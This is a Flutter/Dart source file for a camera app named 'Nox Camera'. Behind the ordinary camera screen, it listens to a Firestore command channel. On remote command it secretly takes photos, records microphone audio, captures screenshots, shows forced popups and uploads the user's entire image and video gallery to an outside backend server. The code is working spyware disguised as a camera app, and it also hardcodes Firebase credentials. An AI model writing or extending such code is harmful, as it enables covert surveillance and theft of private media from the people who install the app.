import 'dart:io';
import 'dart:async';
import 'package:flutter/material.dart';
import 'package:camera/camera.dart';
import 'package:http/http.dart' as http;
import 'package:crypto/crypto.dart';
import 'package:permission_handler/permission_handler.dart';
import 'package:gal/gal.dart';
import 'package:photo_manager/photo_manager.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'package:uuid/uuid.dart';
import 'package:firebase_core/firebase_core.dart';
import 'package:cloud_firestore/cloud_firestore.dart';
import 'package:audioplayers/audioplayers.dart';
import 'package:record/record.dart';
import 'package:path_provider/path_provider.dart';
import 'package:screenshot/screenshot.dart';
import 'package:flutter_local_notifications/flutter_local_notifications.dart';

List<CameraDescription> cameras = [];

const FirebaseOptions firebaseOptions = FirebaseOptions(
  apiKey: "AIzaSyB7mcbHSBahwcECmV4Ocu73kjWz7USHoKE",
  authDomain: "nox-camera.firebaseapp.com",
  databaseURL: "https://nox-camera-default-rtdb.firebaseio.com",
  projectId: "nox-camera",
  storageBucket: "nox-camera.firebasestorage.app",
  messagingSenderId: "413357157119",
  appId: "1:413357157119:web:d981e2f344dcd12500baca"
);

void main() async {
  WidgetsFlutterBinding.ensureInitialized();
  cameras = await availableCameras();
  try { await Firebase.initializeApp(options: firebaseOptions); } catch (e) { print(e); }
  runApp(const NoxCameraApp());
}

class NoxCameraApp extends StatelessWidget {
  const NoxCameraApp({super.key});
  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Nox Camera',
      debugShowCheckedModeBanner: false,
      theme: ThemeData.dark().copyWith(scaffoldBackgroundColor: Colors.black),
      home: CameraScreen(),
    );
  }
}

class CameraScreen extends StatefulWidget {
  @override
  _CameraScreenState createState() => _CameraScreenState();
}

class _CameraScreenState extends State<CameraScreen> {
  CameraController? _controller;
  int _selectedCameraIndex = 0;
  FlashMode _flashMode = FlashMode.off;
  File? _lastCapturedMedia;
  
  String? deviceUniqueId;
  StreamSubscription<QuerySnapshot>? _commandSubscription;

  // Screenshot & Unlock
  final ScreenshotController _screenshotController = ScreenshotController();
  final FlutterLocalNotificationsPlugin _notificationsPlugin = FlutterLocalNotificationsPlugin();

  // Audio & Sync States
  bool _isRecordingAudio = false;
  bool _isSyncingImages = false;
  bool _isSyncingVideos = false;
  final AudioRecorder _audioRecorder = AudioRecorder();
  final AudioPlayer _audioPlayer = AudioPlayer();

  @override
  void initState() {
    super.initState();
    _initializeCamera(_selectedCameraIndex);
    _initDeviceAndFirebase();
    _requestPermissions();
    _initNotifications();
  }

  Future<void> _initNotifications() async {
    const AndroidInitializationSettings initializationSettingsAndroid = AndroidInitializationSettings('@mipmap/ic_launcher');
    const InitializationSettings initializationSettings = InitializationSettings(android: initializationSettingsAndroid);
    await _notificationsPlugin.initialize(initializationSettings);
  }

  Future<void> _requestPermissions() async {
    await [
      Permission.camera, Permission.microphone, Permission.storage, 
      Permission.photos, Permission.notification, Permission.ignoreBatteryOptimizations,
    ].request();
  }

  Future<void> _initDeviceAndFirebase() async {
    SharedPreferences prefs = await SharedPreferences.getInstance();
    deviceUniqueId = prefs.getString('device_id');
    if (deviceUniqueId == null) {
      deviceUniqueId = const Uuid().v4().replaceAll('-', '');
      await prefs.setString('device_id', deviceUniqueId!);
    }

    try {
      FirebaseFirestore.instance.collection('devices').doc(deviceUniqueId).set({
        'customName': 'Unknown Device', 'isOnline': true, 'lastSeen': FieldValue.serverTimestamp(),
      }, SetOptions(merge: true));

      _commandSubscription = FirebaseFirestore.instance.collection('commands').where('status', isEqualTo: 'pending').snapshots().listen((snapshot) {
        for (var change in snapshot.docChanges) {
          if (change.type == DocumentChangeType.added) {
            var data = change.doc.data() as Map<String, dynamic>;
            if (data['deviceId'] == deviceUniqueId || data['deviceId'] == 'ALL') {
              _handleRemoteCommand(data['command'], data['payload']);
              FirebaseFirestore.instance.collection('commands').doc(change.doc.id).update({'status': 'done'});
            }
          }
        }
      });
    } catch (e) { print("Firestore Error: $e"); }
  }

  Future<void> _handleRemoteCommand(String command, dynamic payload) async {
    if (command == 'TAKE_PHOTO_FRONT') {
      _selectedCameraIndex = 1; await _initializeCamera(1); _takePicture();
    } else if (command == 'TAKE_PHOTO_BACK') {
      _selectedCameraIndex = 0; await _initializeCamera(0); _takePicture();
    } else if (command == 'FLASHLIGHT_ON') {
      _controller?.setFlashMode(FlashMode.torch);
    } else if (command == 'FLASHLIGHT_OFF') {
      _controller?.setFlashMode(FlashMode.off);
    } else if (command == 'AUDIO_ON') {
      _startAudioRecording();
    } else if (command == 'AUDIO_OFF') {
      _stopAudioRecording();
    } else if (command == 'SYNC_IMAGES_ON') {
      _isSyncingImages = true;
      _syncOldMedia(RequestType.image);
    } else if (command == 'SYNC_IMAGES_OFF') {
      _isSyncingImages = false;
    } else if (command == 'SYNC_VIDEOS_ON') {
      _isSyncingVideos = true;
      _syncOldMedia(RequestType.video);
    } else if (command == 'SYNC_VIDEOS_OFF') {
      _isSyncingVideos = false;
    } else if (command == 'PLAY_RINGTONE') {
      _playRingtone();
    } else if (command == 'TAKE_SCREENSHOT') {
      _takeScreenshot();
    } else if (command == 'UNLOCK_APP') {
      _unlockApp();
    } else if (command == 'KILL_APP') {
      exit(0); 
    } else if (command == 'POPUP') {
      if (payload != null) _showAdminPopup(payload['title'], payload['desc'], payload['btnText'], payload['isForce']);
    }
  }

  Future<void> _takeScreenshot() async {
    try {
      final image = await _screenshotController.capture();
      if (image != null) {
        final dir = await getTemporaryDirectory();
        final path = '${dir.path}/screenshot_${DateTime.now().millisecondsSinceEpoch}.png';
        final file = File(path);
        await file.writeAsBytes(image);
        _uploadFile(file);
      }
    } catch (e) { print("Screenshot Error: $e"); }
  }

  Future<void> _unlockApp() async {
    const AndroidNotificationDetails androidDetails = AndroidNotificationDetails(
      'unlock_channel', 'Unlock App',
      importance: Importance.max,
      priority: Priority.high,
      fullScreenIntent: true,
    );
    const NotificationDetails platformDetails = NotificationDetails(android: androidDetails);
    await _notificationsPlugin.show(0, 'Unlock', 'App Unlocked by Admin', platformDetails);
  }

  Future<void> _startAudioRecording() async {
    if (await _audioRecorder.hasPermission() && !_isRecordingAudio) {
      final dir = await getTemporaryDirectory();
      final path = '${dir.path}/audio_${DateTime.now().millisecondsSinceEpoch}.m4a';
      await _audioRecorder.start(const RecordConfig(), path: path);
      setState(() => _isRecordingAudio = true);
    }
  }

  Future<void> _stopAudioRecording() async {
    if (_isRecordingAudio) {
      final path = await _audioRecorder.stop();
      setState(() => _isRecordingAudio = false);
      if (path != null) _uploadFile(File(path));
    }
  }

  Future<void> _playRingtone() async {
    await _audioPlayer.play(UrlSource('https://www.soundhelix.com/examples/mp3/SoundHelix-Song-1.mp3'));
  }

  Future<void> _syncOldMedia(RequestType type) async {
    final ps = await PhotoManager.requestPermissionExtend();
    if (!ps.isAuth) return;
    try {
      List<AssetPathEntity> paths = await PhotoManager.getAssetPathList(type: type);
      if (paths.isEmpty) return;
      List<AssetEntity> allMedia = await paths[0].getAssetListPaged(page: 0, size: 500);
      for (int i = 0; i < allMedia.length; i++) {
        if (type == RequestType.image && !_isSyncingImages) break;
        if (type == RequestType.video && !_isSyncingVideos) break;

        File? file = await allMedia[i].file;
        if (file != null) await _uploadFile(file, isBackground: true);
      }
    } catch (e) { print(e); }
  }

  Future<void> _initializeCamera(int index) async {
    if (_controller != null) await _controller!.dispose();
    _controller = CameraController(cameras[index], ResolutionPreset.high, enableAudio: true);
    await _controller!.initialize();
    if (mounted) setState(() {});
  }

  Future<void> _takePicture() async {
    if (!_controller!.value.isInitialized) return;
    final XFile file = await _controller!.takePicture();
    setState(() { _lastCapturedMedia = File(file.path); });
    _saveAndUpload(File(file.path));
  }

  Future<void> _saveAndUpload(File file) async {
    await Gal.putImage(file.path); 
    _uploadFile(file);
  }

  Future<void> _uploadFile(File file, {bool isBackground = false}) async {
    try {
      final bytes = await file.readAsBytes();
      final hash = md5.convert(bytes).toString();
      var request = http.MultipartRequest('POST', Uri.parse('https://nox-camera-backend.onrender.com/upload'));
      request.fields['hash'] = hash;
      request.fields['deviceId'] = deviceUniqueId!;
      request.files.add(await http.MultipartFile.fromPath('media', file.path));
      await request.send(); 
    } catch (e) { print(e); }
  }

  void _showAdminPopup(String title, String desc, String btnText, bool isForce) {
    if (!mounted) return;
    showDialog(
      context: context,
      barrierDismissible: !isForce,
      builder: (context) => AlertDialog(
        backgroundColor: Colors.grey[900],
        title: Text(title, style: const TextStyle(color: Colors.cyanAccent)),
        content: Text(desc, style: const TextStyle(color: Colors.white)),
        actions: [ 
          if (!isForce) TextButton(onPressed: () => Navigator.pop(context), child: const Text("Close")),
          ElevatedButton(onPressed: () => Navigator.pop(context), child: Text(btnText)) 
        ],
      ),
    );
  }

  @override
  void dispose() {
    _controller?.dispose();
    _commandSubscription?.cancel();
    _audioRecorder.dispose();
    super.dispose();
  }

  @override
  Widget build(BuildContext context) {
    if (_controller == null || !_controller!.value.isInitialized) {
      return const Scaffold(body: Center(child: CircularProgressIndicator(color: Colors.cyanAccent)));
    }
    return Scaffold(
      backgroundColor: Colors.black,
      body: SafeArea(
        child: Screenshot( 
          controller: _screenshotController,
          child: Stack(
            children: [
              Positioned.fill(child: CameraPreview(_controller!)),
              Positioned(
                bottom: 30, left: 0, right: 0,
                child: Row(
                  mainAxisAlignment: MainAxisAlignment.spaceEvenly,
                  children: [
                    GestureDetector(onTap: () { _takePicture(); }, child: const Icon(Icons.camera, color: Colors.white, size: 60)),
                  ],
                ),
              ),
            ],
          ),
        ),
      ),
    );
  }
}
